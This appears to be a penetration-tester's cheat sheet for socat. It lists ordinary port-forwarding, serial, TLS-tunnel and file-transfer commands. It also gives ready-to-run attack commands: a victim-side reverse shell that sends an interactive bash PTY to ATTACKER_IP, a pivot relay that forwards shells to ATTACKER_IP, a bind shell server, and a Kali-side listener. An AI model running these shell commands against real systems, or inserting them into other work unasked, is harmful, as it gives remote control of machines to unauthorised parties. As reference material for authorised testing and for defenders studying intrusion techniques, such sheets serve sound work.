# Introduction

+ socat is the Swiss-army knife of networking: a bidirectional relay between nearly arbitrary "addresses" (TCP/UDP sockets, files, TTYs, pipes, exec'd processes, SSL).
+ Perfect for port forwarding, reverse-shell relaying, encrypted tunnels, and TTY upgrades — anything netcat does plus much more.
+ Reads address pairs: `socat <address1> <address2>`; traffic is relayed both ways, with per-address options after commas.

# Commands

1. **Simple port forwarder:**
```bash
$ socat TCP-LISTEN:5555,fork TCP:10.0.0.5:80
```

2. **Reverse shell relay (run on a pivot host):**
```bash
$ socat TCP-LISTEN:9001,fork,reuseaddr TCP:ATTACKER_IP:9001
```

3. **Fully robust reverse shell (victim side) + PTY listener (Kali side):**
```bash
$ socat EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane TCP:ATTACKER_IP:4444
$ socat FILE:$(tty),raw,echo=0 TCP-LISTEN:4444
```
+ Gives a full PTY (tabs, history, Ctrl+C) — the best socat-based TTY upgrade.

4. **Bind shell server (spawn a shell per connection):**
```bash
$ socat TCP-LISTEN:4444,reuseaddr,fork EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane
```

5. **Serial/TTY relay (`sane` serial console over TCP):**
```bash
$ socat FILE:/dev/ttyS0,b19200,raw,echo=0 TCP-LISTEN:2222,reuseaddr
```

6. **Encrypted TCP tunnel / file transfer over TCP (unidirectional):**
```bash
$ socat TCP-LISTEN:443,fork,reuseaddr openssl:10.0.0.9:8080,verify=0
$ socat -u FILE:data.zip TCP-LISTEN:4444,reuseaddr,fork
```

## Options

+ `fork` — child process per connection; `reuseaddr` — allow immediate port rebind.
+ `pty,stderr,sane` — pseudo-terminal + sane termios for EXEC shells.
+ `openssl:...` / `openssl-listen:...` — TLS endpoints (`verify=0` skips cert checks).
+ `-u` — unidirectional one-way data flow; `-d`/`-ddd` verbose debugging.

## Notes

+ Kali: `apt install socat`; Arch: `pacman -S socat`.
+ UDP endpoints work too (`UDP-LISTEN:port` / `UDP:host:port`); keep relays alive with `nohup ... &` or a systemd unit.
